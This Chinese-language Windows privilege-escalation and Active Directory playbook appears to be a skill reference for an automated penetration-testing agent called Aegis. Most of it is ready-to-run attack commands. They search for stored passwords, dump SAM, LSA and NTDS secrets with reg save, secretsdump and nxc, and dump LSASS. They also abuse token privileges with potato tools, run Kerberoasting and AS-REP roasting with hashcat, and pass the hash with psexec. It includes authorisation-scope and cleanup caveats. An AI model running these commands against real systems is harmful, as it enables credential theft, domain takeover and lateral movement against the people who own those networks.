# Windows 主机提权与凭据 — 实战手册 (windows-privesc)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

> 占位符：`<HOST>` `<USER>` `<PASS>` `<DOMAIN>` `<DC>` `<SHARE>`。命令区分「攻击机侧（Linux）」与「目标机侧（PowerShell/CMD）」，执行前先确认当前所在位置。

## Windows 枚举基线 (Windows Enumeration) <a id="win-enum"></a>

### 1. 适用场景
- 已获得 Windows 低权执行能力（WinRM / SMB 命令执行 / 反弹 Shell / Web RCE）。

### 2. 标准排查作业流 (SOP)

目标机侧（PowerShell/CMD，输出重定向到文件后取回，禁止刷屏）：

```cmd
whoami /all
hostname & systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Hotfix(s)"
wmic qfe get HotFixID,InstalledOn | more
net user & net localgroup administrators & net group "Domain Admins" /domain
wmic service get name,displayname,pathname,startmode,startname
schtasks /query /fo LIST /v | findstr /I /C:"TaskName" /C:"Run As User" /C:"Task To Run"
netstat -ano | findstr LISTENING
```

攻击机侧（免交互批量执行，注意单引号转义）：

```bash
# WinRM（5985/5986）
nxc winrm <HOST> -u '<USER>' -p '<PASS>' -x "whoami /all"
evil-winrm -i <HOST> -u '<USER>' -p '<PASS>'

# SMB 命令执行（需管理员）
impacket-wmiexec <DOMAIN>/<USER>:<PASS>@<HOST> "whoami /all"
impacket-psexec  <DOMAIN>/<USER>:<PASS>@<HOST>
```

可写目录快速判定（目标机侧）：

```cmd
icacls "C:\Program Files" "C:\Program Files (x86)" "C:\Windows\Temp" "%TEMP%"
```

### 3. 验证判据 (Oracle)
- `whoami /priv` 中特权清单是后续路径选择的依据；
- `systeminfo` 的 OS 版本 + 补丁列表必须落盘，作为 CVE 匹配输入。

### 4. 注意事项与限制
- 不要在 3389 上盲目尝试图形登录（慢且易锁定账号）；
- 优先 WinRM（可脚本化），SMB 执行噪声更大。

---

## 凭据猎取 (Credential Harvest) <a id="credential-harvest"></a>

### 1. 适用场景
- 已能读文件系统或共享；目标是拿到可直接复用的口令/哈希。

### 2. 标准排查作业流 (SOP)

```powershell
# 1) 无人值守安装文件（明文或 base64 口令）
Get-ChildItem -Path C:\ -Include unattend.xml,sysprep.inf,sysprep.xml -Recurse -ErrorAction SilentlyContinue |
  Select-String -Pattern "Password|Username"

# 2) PSReadLine 历史（管理员敲过的命令，常含明文口令）
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -ErrorAction SilentlyContinue

# 3) IIS / 应用配置
Get-ChildItem C:\inetpub\wwwroot -Recurse -Include web.config,*.config -ErrorAction SilentlyContinue |
  Select-String -Pattern "connectionString|password|user id"

# 4) 计划任务/服务脚本中的硬编码口令
findstr /S /I /C:"password" C:\scripts\* C:\ProgramData\* 2>nul | more
```

GPP `cpassword`（域内 SYSVOL，任何域用户可读）：

```bash
impacket-Get-GPPPassword <DOMAIN>/<USER>:<PASS>@<DC>
```

注册表 hive / SAM（**需要管理员权限**，先 `reg save` 到临时目录，取证后删除）：

```cmd
reg save HKLM\SAM C:\Windows\Temp\sam.hive
reg save HKLM\SYSTEM C:\Windows\Temp\system.hive
reg save HKLM\SECURITY C:\Windows\Temp\security.hive
```

```bash
# 取回后离线解析
impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL
```

已具管理员凭据时可直接远程转储（高噪声，谨慎）：

```bash
nxc smb <HOST> -u '<USER>' -p '<PASS>' --sam --lsa
nxc smb <HOST> -u '<USER>' -p '<PASS>' --ntds     # 域控
impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<HOST>
```

### 3. 验证判据 (Oracle)
- 明文口令或 NTLM 哈希可成功认证（`nxc smb` 显示 `[+]`）；
- 哈希需用 `nxc smb -H <NTHASH>` 或 `impacket-psexec -hashes :<NTHASH>` 复验。

### 4. 注意事项与限制
- 严禁在非管理员权限下尝试 LSASS dump（必失败且触发 EDR）；
- 转储文件属高敏证据，解析后立即删除目标侧临时文件；
- 口令/哈希只登记到 `aegis_record_credential`，不得写入任何持久文件。

---

## 服务与路径提权 (Service & Path Privilege Escalation) <a id="service-privesc"></a>

### 1. 适用场景
- 当前用户对某服务二进制/父目录/配置有写权限，或服务路径未加引号。

### 2. 标准排查作业流 (SOP)

无引号服务路径（经典一行；只筛非系统路径）：

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```

命中后**先验证父目录可写**（不可写则放弃该路径）：

```cmd
icacls "C:\Program Files\Vendor\Product Name"
```

可写服务二进制：

```cmd
icacls "C:\Path\To\service.exe"
sc qc <SERVICE_NAME>
```

`AlwaysInstallElevated`：

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
两处均为 `0x1` 才成立；此时任意 MSI 以 SYSTEM 安装。

可写计划任务脚本（低频路径）：查找任务 `Task To Run` 指向的 `.bat`/`.ps1`，用 `icacls` 验证当前用户可写。

### 3. 验证判据 (Oracle)
- 写入的二进制被执行并回连（或服务重启后 `whoami` 变为 `nt authority\system`）；
- 仅「目录可写 + 服务路径未加引号」是候选，不是漏洞结论。

### 4. 注意事项与限制
- 不要 `sc stop/start` 生产服务；优先等自动启动/计划任务触发；
- 上传的二进制放在可写目录并在验证后删除；
- 32/64 位必须匹配（`systeminfo` 的 `System Type`）。

---

## 令牌窃取与特权滥用 (Token Impersonation) <a id="token-impersonation"></a>

### 1. 适用场景
- `whoami /priv` 显示 `SeImpersonatePrivilege`（服务账户/IIS/SQL Server 常见）、`SeBackupPrivilege`、`SeDebugPrivilege`、`SeTakeOwnershipPrivilege`。

### 2. 标准排查作业流 (SOP)

| 特权 | 低成本原语 | 说明 |
| :--- | :--- | :--- |
| `SeImpersonate` | PrintSpoofer / GodPotato / JuicyPotato | 按 OS 版本选：2016/2019 优先 PrintSpoofer，2012~2022 可试 GodPotato；旧版可试 JuicyPotato |
| `SeBackup` | `robocopy /b` 复制 SAM/SYSTEM 或用 diskshadow 挂载卷影 | 复制后离线 `secretsdump LOCAL` |
| `SeDebug` | 转储 LSASS（`procdump`/`comsvcs.dll MiniDump`） | 高噪声，需管理员上下文 |
| `SeTakeOwnership` | 取得系统文件/目录所有权后替换 | 仅最后手段 |

```cmd
whoami /priv
:: 仅确认可利用性；具体二进制需按目标架构/版本准备并上传
```

### 3. 验证判据 (Oracle)
- 新进程 `whoami` 返回 `nt authority\system`；
- `SeBackup` 路径以成功解析出本地管理员哈希为准。

### 4. 注意事项与限制
- 土豆家族对 OS build 极敏感，版本不匹配会直接失败，失败 2 次即换路径；
- 上传的可执行文件必须验证架构（x86/x64）并清理。

---

## 域内低成本三件套 (AD Quick Wins) <a id="ad-quickwins"></a>

### 1. 适用场景
- 已获得任意域账号（哪怕是低权），且能访问 DC 的 `88/389/445`。

### 2. 标准排查作业流 (SOP)

```bash
# 0) 必做：先看口令策略，避免锁定
nxc smb <DC> -u '<USER>' -p '<PASS>' --pass-pol

# 1) Kerberoast：申请服务票据后离线破解
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile /tmp/kerb.txt
hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt --force

# 2) AS-REP Roast：无需预认证的账号
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile /tmp/users.txt -no-pass -format hashcat -outputfile /tmp/asrep.txt
hashcat -m 18200 /tmp/asrep.txt /usr/share/wordlists/rockyou.txt --force
# 字典与通用哈希破解 SOP 见 forensics-stego#hash-cracking

# 3) Pass-the-Hash：拿到 NTLM 后直接复用
nxc smb <HOST> -u '<USER>' -H '<NTHASH>'
impacket-psexec -hashes :<NTHASH> '<DOMAIN>/<USER>'@<HOST>
```

### 3. 验证判据 (Oracle)
- `GetUserSPNs`/`GetNPUsers` 输出 `$krb5tgs$`/`$krb5asrep$` 哈希；
- 破解成功需用明文口令复验登录；
- PtH 成功以 `nxc` 出现 `[+]` 且能执行 `whoami` 为准。

### 4. 注意事项与限制
- Kerberoast 只申请票据、不锁定账号，但会产生 4769 日志；
- AS-REP 需先有用户清单；
- 破解使用本地字典，禁止依赖在线查库；
- 域内横向仅限授权范围，不做全域扫描。
